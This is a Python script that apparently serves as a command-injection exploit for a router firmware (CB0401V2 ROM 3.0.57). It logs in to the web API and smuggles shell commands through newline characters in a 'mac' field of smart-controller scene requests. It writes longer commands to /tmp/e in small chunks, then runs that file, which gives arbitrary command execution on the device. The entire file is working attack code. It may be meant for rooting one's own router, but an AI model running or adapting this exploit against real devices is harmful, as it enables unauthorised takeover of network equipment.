#!/usr/bin/env python3
"""Minimal SC exploit for CB0401V2 ROM 3.0.57.
SC on this firmware crashes after 2 scene ops, so we pack everything
into ONE tiny_exec using \\n command separators in the mac field (21 char limit).
Called by open_ssh.sh; not a standalone tool."""
import sys, json, time, hashlib, re
try:
    import requests
except ImportError:
    sys.exit("ERROR: python3 requests library not found")

requests.packages.urllib3.disable_warnings()

router_ip = sys.argv[1]
web_password = sys.argv[2]
# Each arg is a command string; \n within it = shell newline
commands = sys.argv[3:]

base = f"http://{router_ip}/cgi-bin/luci"

VULN_OVERHEAD = 78  # len of sysapi macfilter template including ;;\nwan=no etc.
MAX_CMD = 100 - 1 - VULN_OVERHEAD  # = 21

# --- Login (SHA256 + logtype=2, matching gateway.py exactly) ---
page = requests.get(f"{base}/web", timeout=(2, 10), verify=False).text
key = re.search(r"key:\s*'([^']+)'", page).group(1)
did = re.search(r"deviceId\s*=\s*'([^']+)'", page).group(1)
nonce = f"0_{did}_{int(time.time())}_{hash(time.time()) % 10000}"
account = hashlib.sha256((web_password + key).encode()).hexdigest()
pwd_hash = hashlib.sha256((nonce + account).encode()).hexdigest()
headers = {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}
resp = requests.post(f"{base}/api/xqsystem/login", data={
    "username": "admin", "password": pwd_hash,
    "logtype": "2", "nonce": nonce
}, headers=headers, timeout=(2, 10), verify=False).json()
if resp.get("code") != 0:
    sys.exit(f"LOGIN_FAILED: {resp}")
stok = resp["token"]
api = f"{base}/;stok={stok}/api"
sc_api = f"{api}/xqsmarthome/request_smartcontroller"
print(f"OK stok={stok}", flush=True)

def sc_post(payload, timeout=10):
    """Single SC request — no session, fresh connection each time (like xmir gateway.py)."""
    data = {"payload": json.dumps(payload, separators=(",", ":"))}
    r = requests.post(sc_api, data=data, headers=headers, timeout=(2, timeout), verify=False)
    return r.text

# --- Activate SC executor (set_sys_time writes /tmp/ntp.status) ---
print("ACTIVATE", flush=True)
st = requests.get(f"{api}/misystem/sys_time", timeout=(2, 8), verify=False).json()
t = st.get("time", {})
orig_time = f"{t['year']}-{t['month']}-{t['day']} {t['hour']}:{t['min']}:{t['sec']}"
tz = t.get("timezone", "GMT0")
requests.post(f"{api}/misystem/set_sys_time",
    data={"time": orig_time, "timezone": tz},
    headers=headers, timeout=(2, 8), verify=False)
print("WAIT 15s for SC executor...", flush=True)
time.sleep(15)

# --- Clear old scenes (one SC call) ---
try:
    res = sc_post({"command": "reset_scenes"}, timeout=5)
    print(f"RESET: {res[:60]}", flush=True)
except Exception as e:
    print(f"RESET failed (continuing): {e}", flush=True)
time.sleep(2)

# --- tiny_exec: one scene = one short command (≤21 chars) ---
x_min = 30

def tiny_exec(cmd, act_delay=3):
    global x_min
    if len(cmd) > MAX_CMD:
        raise ValueError(f"cmd too long ({len(cmd)}>{MAX_CMD}): {cmd}")
    x_min += 1
    hh = x_min // 60 % 24
    mm = x_min % 60
    pdata = {
        "command": "scene_setting",
        "name": f"it3_{hh}_{mm}",
        "action_list": [{
            "thirdParty": "xmrouter", "delay": 17, "type": "wan_block",
            "payload": {"command": "wan_block", "mac": f"\n{cmd}\n"}
        }],
        "launch": {"timer": {"time": f"{hh}:{mm}", "repeat": "0", "enabled": True}}
    }
    res = sc_post(pdata)
    dres = json.loads(res)
    if dres.get("code") != 0:
        raise Exception(f"scene_setting failed: {res}")
    scene_id = dres["id"]
    try:
        res2 = sc_post({"command": "scene_start_by_crontab",
                         "time": f"{hh}:{mm}", "week": 0}, timeout=15)
        try:
            dres2 = json.loads(res2)
            if dres2.get("code") != 0:
                print(f"  [crontab code={dres2['code']}, treating as OK]", flush=True)
        except json.JSONDecodeError:
            print(f"  [504/parse err, treating as OK]", flush=True)
    except (requests.exceptions.ReadTimeout, requests.exceptions.ConnectionError):
        print(f"  [http timeout, treating as OK]", flush=True)
    time.sleep(act_delay)
    try:
        sc_post({"command": "scene_delete", "id": scene_id}, timeout=5)
    except Exception:
        pass
    time.sleep(0.5)

def exec_cmd(command, fn='/tmp/e'):
    """Write long command to file in chunks, then sh it (like xmir exec_cmd)."""
    spec_sym = ['"', '\\', '`', '$', '\n']
    amode = ">"
    txtlst = []
    txt = ""
    for sym in command:
        flen = len(f'echo -n ""{amode}{fn}')
        max_txt = MAX_CMD - flen
        if len(txt) >= max_txt:
            txtlst.append(('t', txt, amode))
            amode = ">>"
            txt = ""
        if sym in spec_sym:
            if txt:
                txtlst.append(('t', txt, amode))
                amode = ">>"
                txt = ""
            txtlst.append(('s', sym, amode))
            amode = ">>"
            continue
        txt += sym
    if txt:
        txtlst.append(('t', txt, amode))
    for kind, val, am in txtlst:
        if kind == 's':
            esc = {'\\': '\\\\', '"': '\\"', '`': '\\`', '$': '\\$', '\n': '\\n'}[val]
            tiny_exec(f'echo -ne "{esc}"{am}{fn}')
        else:
            tiny_exec(f'echo -n "{val}"{am}{fn}')
    tiny_exec(f"chmod +x {fn}")
    tiny_exec(f"sh {fn}")

# --- Execute commands ---
for cmd in commands:
    if len(cmd) <= MAX_CMD:
        print(f"TINY: {cmd}", flush=True)
        tiny_exec(cmd)
    else:
        print(f"EXEC_CMD: {cmd}", flush=True)
        exec_cmd(cmd)

# --- Restore time ---
try:
    requests.post(f"{api}/misystem/set_sys_time",
        data={"time": orig_time, "timezone": tz},
        headers=headers, timeout=(2, 8), verify=False)
except Exception:
    pass

print("DONE", flush=True)
